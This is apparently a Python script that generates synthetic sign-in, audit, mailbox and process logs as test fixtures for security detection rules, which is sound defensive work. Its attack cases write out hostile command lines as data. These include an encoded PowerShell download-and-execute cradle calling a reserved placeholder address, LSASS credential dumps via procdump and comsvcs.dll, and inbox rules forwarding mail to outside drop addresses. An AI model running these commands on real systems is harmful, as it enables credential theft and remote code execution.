"""Write tests/data/<rule>/{attack,benign}.json. The same seed always gives the same files.

Each file has the time the rule runs at ("now"), the tables, and for attacks the exact entities the rule
must return. Attack files also hold normal activity, so a rule that matches everything fails.
"""

import base64
import json
import random
from datetime import timedelta

from lab import logs
from lab.rules import ROOT

NOW = logs.parse("2026-03-02T10:00:00+00:00")
DAY = NOW.replace(hour=0)
ATTACKER_IP = "192.0.2.44"
ADMIN = "adm-r.clarke"
LOCAL_ADMINS_SID = "S-1-5-32-544"


def ago(**amount):
    return NOW - timedelta(**amount)


def failures(rng, start, seconds, count, user, ip, place, result="50126"):
    return [
        logs.signin(
            rng, start + timedelta(seconds=seconds * n) + logs.jitter(rng, seconds // 2), user, ip, place, result
        )
        for n in range(count)
    ]


def password_spray(rng, attack):
    rows = logs.usual_signins(rng, DAY, until=NOW)
    if attack:
        start = ago(minutes=50)
        for number, user in enumerate(rng.sample(logs.USERS, 22)):
            time = start + timedelta(seconds=110 * number) + logs.jitter(rng, 40)
            result = "50076" if number == 17 else "50126"
            rows.append(logs.signin(rng, time, user, ATTACKER_IP, logs.BUCHAREST, result))
        return {"SigninLogs": rows}, {"IP": [ATTACKER_IP]}
    # Passwords expired over the weekend: many people on the shared office address get it wrong, then right.
    for user in rng.sample(logs.USERS, 9):
        time = ago(minutes=55) + logs.jitter(rng, 2700)
        rows += failures(rng, time, 20, rng.randint(1, 2), user, logs.OFFICE_IP, logs.MANCHESTER)
        rows.append(logs.signin(rng, time + timedelta(minutes=1), user, logs.OFFICE_IP, logs.MANCHESTER, mfa=True))
    # One phone keeps trying an old password.
    rows += failures(rng, ago(minutes=58), 90, 35, "t.brown", logs.home_ip("t.brown"), logs.LEEDS)
    return {"SigninLogs": rows}, "expired passwords behind the office address, and one phone with an old password"


def brute_force_success(rng, attack):
    rows = logs.usual_signins(rng, DAY, until=NOW)
    if attack:
        rows += failures(rng, ago(minutes=40), 25, 28, "k.osei", ATTACKER_IP, logs.BUCHAREST)
        rows.append(logs.signin(rng, ago(minutes=27), "k.osei", ATTACKER_IP, logs.BUCHAREST, "50076"))
        return {"SigninLogs": rows}, {"Account": [logs.upn("k.osei")], "IP": [ATTACKER_IP]}
    rows += failures(rng, ago(minutes=30), 30, 6, "c.murphy", logs.OFFICE_IP, logs.MANCHESTER)
    rows.append(logs.signin(rng, ago(minutes=26), "c.murphy", logs.OFFICE_IP, logs.MANCHESTER, mfa=True))
    rows += failures(rng, ago(minutes=55), 60, 40, "t.brown", logs.home_ip("t.brown"), logs.LEEDS)
    rows.append(logs.signin(rng, ago(minutes=20), "t.brown", logs.OFFICE_IP, logs.MANCHESTER, mfa=True))
    return {"SigninLogs": rows}, (
        "six wrong guesses after a holiday, and a phone at home with an old password while its owner "
        "signs in at the office"
    )


def impossible_travel(rng, attack):
    # The fixed users below must not also get a random home or office sign-in.
    others = [user for user in logs.USERS if user not in ("d.evans", "l.chen", "h.ali", "n.shah")]
    rows = logs.usual_signins(rng, DAY, others, until=NOW)
    if attack:
        rows.append(logs.signin(rng, ago(hours=2), "l.chen", logs.home_ip("l.chen"), logs.MANCHESTER, mfa=True))
        rows.append(logs.signin(rng, ago(minutes=35), "l.chen", ATTACKER_IP, logs.SINGAPORE))
        return {"SigninLogs": rows}, {"Account": [logs.upn("l.chen")], "IP": [ATTACKER_IP]}
    rows.append(logs.signin(rng, ago(minutes=50), "d.evans", logs.home_ip("d.evans"), logs.MANCHESTER, mfa=True))
    rows.append(logs.signin(rng, ago(minutes=42), "d.evans", logs.VPN_IP, logs.FRANKFURT, mfa=True))
    rows.append(logs.signin(rng, ago(hours=4), "h.ali", logs.home_ip("h.ali"), logs.LEEDS, mfa=True))
    rows.append(logs.signin(rng, ago(minutes=10), "h.ali", "198.51.100.200", logs.PARIS, agent=logs.IPHONE, mfa=True))
    rows.append(logs.signin(rng, ago(minutes=30), "n.shah", logs.home_ip("n.shah"), logs.MANCHESTER, mfa=True))
    rows.append(logs.signin(rng, ago(minutes=28), "n.shah", "198.51.100.201", logs.LONDON, agent=logs.IPHONE, mfa=True))
    return {"SigninLogs": rows}, (
        "a home worker who connects to the company VPN in Frankfurt, a traveller who really flew to Paris, "
        "and a phone that its network places in London"
    )


def mfa_fatigue(rng, attack):
    rows = logs.usual_signins(rng, DAY, until=NOW)
    if attack:
        rows += failures(rng, ago(minutes=45), 45, 9, "u.eze", ATTACKER_IP, logs.BUCHAREST, "500121")
        rows.append(logs.signin(rng, ago(minutes=37), "u.eze", ATTACKER_IP, logs.BUCHAREST, mfa=True))
        return {"SigninLogs": rows}, {"Account": [logs.upn("u.eze")], "IP": [ATTACKER_IP]}
    rows += failures(rng, ago(minutes=30), 60, 3, "g.wright", logs.OFFICE_IP, logs.MANCHESTER, "500121")
    rows.append(logs.signin(rng, ago(minutes=26), "g.wright", logs.OFFICE_IP, logs.MANCHESTER, mfa=True))
    rows += failures(rng, ago(minutes=100), 1080, 5, "y.lopez", logs.home_ip("y.lopez"), logs.LEEDS, "500121")
    return {"SigninLogs": rows}, (
        "a user whose phone was in another room, and a user with five failed prompts spread over 90 minutes"
    )


def legacy_auth_signin(rng, attack):
    rows = logs.usual_signins(rng, DAY, until=NOW)

    def legacy(time, user, ip, place, result, client, agent):
        return logs.signin(rng, time, user, ip, place, result, client=client, agent=agent)

    if attack:
        rows.append(legacy(ago(minutes=30), "p.novak", ATTACKER_IP, logs.BUCHAREST, "0", "IMAP4", "python-imaplib"))
        return {"SigninLogs": rows}, {"Account": [logs.upn("p.novak")], "IP": [ATTACKER_IP]}
    for minutes in (50, 35, 20, 5):
        rows.append(
            legacy(
                ago(minutes=minutes),
                "svc-scanner",
                logs.OFFICE_IP,
                logs.MANCHESTER,
                "0",
                "Authenticated SMTP",
                "ScanStation/4.2",
            )
        )
        rows.append(legacy(ago(minutes=minutes), "p.novak", ATTACKER_IP, logs.BUCHAREST, "50126", "IMAP4", ""))
    return {"SigninLogs": rows}, "the office scanner that sends mail with SMTP AUTH, and failed IMAP attempts"


def privileged_role_assignment(rng, attack):
    rows = [
        logs.role_change(rng, ago(minutes=50), "w.green", "Directory Readers", user=ADMIN),
        logs.role_change(rng, ago(minutes=40), ADMIN, "Global Administrator", app="MS-PIM"),
    ]
    if attack:
        rows.append(
            logs.role_change(rng, ago(minutes=20), "j.taylor", "Global Administrator", user="h.ali", ip=ATTACKER_IP)
        )
        return {"AuditLogs": rows}, {"Account": [logs.upn("j.taylor")], "IP": [ATTACKER_IP]}
    return {"AuditLogs": rows}, (
        "an admin who activates an eligible Global Administrator role through PIM, and a low-privilege role"
    )


def oauth_app_consent(rng, attack):
    rows = [
        logs.consent(
            rng,
            ago(minutes=55),
            "s.ahmed",
            logs.OFFICE_IP,
            "Room Booker",
            "5d0c1f5e-0f6a-4c3e-9d53-6c1f0a7be002",
            "openid profile offline_access User.Read",
        ),
        logs.consent(
            rng,
            ago(minutes=45),
            ADMIN,
            logs.OFFICE_IP,
            "Pennine CRM",
            "5d0c1f5e-0f6a-4c3e-9d53-6c1f0a7be001",
            "offline_access Mail.Read User.Read",
            admin=True,
        ),
    ]
    if attack:
        rows.append(
            logs.consent(
                rng,
                ago(minutes=15),
                "f.begum",
                logs.OFFICE_IP,
                "Pennine CRM",
                "c2a1b6f4-77de-4b0f-a4c5-0e9d3b1f7a10",
                "openid offline_access Mail.ReadWrite Files.Read.All",
            )
        )
        return {"AuditLogs": rows}, {"Account": [logs.upn("f.begum")], "CloudApplication": ["Pennine CRM"]}
    return {"AuditLogs": rows}, "admin consent for the reviewed CRM app, and an app that only reads the user profile"


def new_local_admin(rng, attack):
    def event(minutes, event_id, activity, computer, by, sid, name, member=None):
        extra = {"MemberSid": member} if member else {}
        return logs.security(
            ago(minutes=minutes),
            event_id,
            activity,
            computer,
            SubjectUserName=by,
            TargetSid=sid,
            TargetUserName=name,
            **extra,
        )

    created, added = "A user account was created.", "A member was added to a security-enabled local group."
    prefix = "S-1-5-21-1004336348-1177238915-682003330"
    rows = [
        event(50, 4720, created, "KIOSK-02", "adm-b.jones", f"{prefix}-1009", "kiosk"),
        event(49, 4732, added, "KIOSK-02", "adm-b.jones", "S-1-5-32-545", "Users", f"{prefix}-1009"),
        event(35, 4732, added, "LT-107", "adm-b.jones", LOCAL_ADMINS_SID, "Administrators", f"{prefix}-1133"),
    ]
    if attack:
        rows.append(event(20, 4720, created, "SRV-FILE01", "h.ali", f"{prefix}-1021", "svc_update"))
        rows.append(event(18, 4732, added, "SRV-FILE01", "h.ali", LOCAL_ADMINS_SID, "Administrators", f"{prefix}-1021"))
        return {"SecurityEvent": rows}, {"Host": ["SRV-FILE01.pennine.example"], "Account": ["svc_update"]}
    return {"SecurityEvent": rows}, (
        "a new kiosk account that is only a normal user, and the helpdesk giving an existing account admin rights"
    )


def security_log_cleared(rng, attack):
    cleared = "The audit log was cleared."
    rows = [
        logs.security(
            ago(minutes=45), 1102, cleared, "IMGBUILD01", SubjectUserName="svc-imagebuild", SubjectDomainName="PENNINE"
        ),
        logs.security(ago(minutes=30), 1100, "The event logging service has shut down.", "LT-104"),
    ]
    if attack:
        rows.append(
            logs.security(
                ago(minutes=12), 1102, cleared, "SRV-FILE01", SubjectUserName="h.ali", SubjectDomainName="PENNINE"
            )
        )
        return {"SecurityEvent": rows}, {"Host": ["SRV-FILE01.pennine.example"], "Account": ["h.ali"]}
    return {"SecurityEvent": rows}, "the image build that clears its own log, and a log service stop at shutdown"


def lsass_dump(rng, attack):
    rows = logs.usual_processes(rng, ago(minutes=60))
    tools = r"C:\Tools"
    if attack:
        rows += [
            logs.process(
                rng,
                ago(minutes=30),
                "LT-103",
                "h.ali",
                "pd.exe",
                r"pd.exe -accepteula -ma lsass.exe C:\Temp\1.dmp",
                "cmd.exe",
                r"C:\Temp",
                original="procdump",
            ),
            logs.process(
                rng,
                ago(minutes=22),
                "SRV-FILE01",
                "h.ali",
                "rundll32.exe",
                r"rundll32.exe C:\Windows\System32\comsvcs.dll, #24 712 C:\Temp\2.dmp full",
                "powershell.exe",
            ),
        ]
        return {"DeviceProcessEvents": rows}, {
            "Host": ["LT-103.pennine.example", "SRV-FILE01.pennine.example"],
            "Account": ["h.ali"],
        }
    rows += [
        logs.process(
            rng,
            ago(minutes=30),
            "SRV-WEB01",
            ADMIN,
            "procdump64.exe",
            r"procdump64.exe -ma w3wp.exe C:\Dumps",
            "cmd.exe",
            tools,
            original="procdump",
        ),
        logs.process(
            rng,
            ago(minutes=20),
            "SRV-WEB01",
            ADMIN,
            "tasklist.exe",
            'tasklist.exe /fi "imagename eq lsass.exe"',
            "cmd.exe",
        ),
    ]
    return {
        "DeviceProcessEvents": rows
    }, "an admin who dumps a web server process, and one who lists lsass without dumping it"


def external_inbox_forwarding(rng, attack):
    rows = [
        logs.office(rng, ago(minutes=60) + logs.jitter(rng, 3500), user, "MailItemsAccessed", logs.OFFICE_IP)
        for user in logs.USERS[:10]
    ]

    def setting(minutes, user, operation, ip, parameters):
        rows.append(logs.exchange_setting(rng, ago(minutes=minutes), user, operation, ip, parameters))

    if attack:
        setting(
            40,
            "m.oconnor",
            "New-InboxRule",
            ATTACKER_IP,
            {
                "Name": ".",
                "SubjectOrBodyContainsWords": "invoice;payment",
                "ForwardTo": "m.oconnor.pennine@mailbox.example",
                "MarkAsRead": "True",
            },
        )
        setting(
            25,
            "v.singh",
            "Set-Mailbox",
            ATTACKER_IP,
            {
                "Identity": "v.singh",
                "ForwardingSmtpAddress": "smtp:collector@drop.example",
                "DeliverToMailboxAndForward": "True",
            },
        )
        setting(
            10,
            "r.clarke",
            "Set-InboxRule",
            ATTACKER_IP,
            {"Identity": "Archive", "RedirectTo": "rclarke@mailbox.example"},
        )
        return {"OfficeActivity": rows}, {"Account": [logs.upn(u) for u in ("m.oconnor", "r.clarke", "v.singh")]}
    setting(
        50,
        "a.patel",
        "New-InboxRule",
        logs.OFFICE_IP,
        {"Name": "Holiday cover", "ForwardTo": logs.upn("b.jones")},
    )
    setting(
        40,
        "e.kowalski",
        "New-InboxRule",
        logs.OFFICE_IP,
        {"Name": "Depot copies", "ForwardTo": "bookings@pennine-logistics.example"},
    )
    setting(
        30,
        "i.khan",
        "New-InboxRule",
        logs.OFFICE_IP,
        {"Name": "Newsletters", "From": "news@supplier.example", "MoveToFolder": "Reading"},
    )
    setting(20, "n.shah", "Set-Mailbox", logs.OFFICE_IP, {"Identity": "n.shah", "ForwardingSmtpAddress": ""})
    return {"OfficeActivity": rows}, (
        "holiday cover to a colleague, copies to the sister company pennine-logistics.example, a rule about "
        "an outside sender that forwards nothing, and forwarding being switched off"
    )


def encode(script):
    return base64.b64encode(script.encode("utf-16-le")).decode()


def encoded_powershell(rng, attack):
    rows = logs.usual_processes(rng, ago(minutes=60))
    folder = r"C:\Windows\System32\WindowsPowerShell\v1.0"

    def powershell(minutes, device, user, command, parent, name="powershell.exe", original="PowerShell.EXE"):
        rows.append(logs.process(rng, ago(minutes=minutes), device, user, name, command, parent, folder, original))

    if attack:
        # The payloads are inert: 192.0.2.0/24 is reserved for documentation and never answers.
        download = encode("IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.77/a')")
        powershell(
            45,
            "LT-105",
            "e.kowalski",
            f"powershell.exe -nop -w hidden -EncodedCommand {download}",
            "WINWORD.EXE",
        )
        powershell(
            30,
            "LT-109",
            "i.khan",
            f"powershell -NoP -e {encode('whoami /all; net group /domain')}",
            "cmd.exe",
        )
        powershell(15, "SRV-FILE01", "h.ali", f"pwsh.exe -eNc {download}", "wmiprvse.exe", "pwsh.exe", "pwsh.dll")
        return {"DeviceProcessEvents": rows}, {
            "Host": ["LT-105.pennine.example", "LT-109.pennine.example", "SRV-FILE01.pennine.example"]
        }
    inventory = encode("Get-CimInstance Win32_OperatingSystem | Select-Object Version")
    for number in range(1, 7):
        powershell(
            8 * number,
            f"LT-{100 + number}",
            "system",
            f"powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand {inventory}",
            "AgentExecutor.exe",
        )
    powershell(
        25,
        "SRV-WEB01",
        ADMIN,
        r"powershell.exe -File C:\Scripts\Export-Users.ps1 -Encoding UTF8",
        "taskeng.exe",
    )
    powershell(
        12,
        "LT-108",
        "h.ali",
        r"powershell.exe -ExecutionPolicy RemoteSigned -File .\build.ps1",
        "explorer.exe",
    )
    return {"DeviceProcessEvents": rows}, (
        "the Intune agent running the same encoded inventory script on six laptops, and scripts whose "
        "arguments merely start with -e"
    )


BUILDERS = [
    password_spray,
    brute_force_success,
    impossible_travel,
    mfa_fatigue,
    legacy_auth_signin,
    privileged_role_assignment,
    oauth_app_consent,
    external_inbox_forwarding,
    encoded_powershell,
    lsass_dump,
    new_local_admin,
    security_log_cleared,
]


def build(builder, kind):
    rng = random.Random(f"{builder.__name__}/{kind}")
    tables, outcome = builder(rng, kind == "attack")
    for rows in tables.values():
        rows.sort(key=lambda row: row["TimeGenerated"])
    label = "expect" if kind == "attack" else "near_miss"
    return {
        "note": "Synthetic data from lab/generate.py",
        "now": logs.stamp(NOW),
        label: outcome,
        "tables": tables,
    }


def dump(data):
    """JSON with one log row per line, so a change to one row is a one-line diff."""
    tables = data.pop("tables")
    head = json.dumps(data, indent=1)[:-2]
    parts = []
    for name, rows in tables.items():
        lines = ",\n".join("   " + json.dumps(row) for row in rows)
        parts.append(f'  "{name}": [\n{lines}\n  ]')
    return head + ',\n "tables": {\n' + ",\n".join(parts) + "\n }\n}\n"


def write_all():
    for builder in BUILDERS:
        folder = ROOT / "tests" / "data" / builder.__name__
        folder.mkdir(parents=True, exist_ok=True)
        for kind in ("attack", "benign"):
            (folder / f"{kind}.json").write_text(dump(build(builder, kind)))
    return len(BUILDERS) * 2
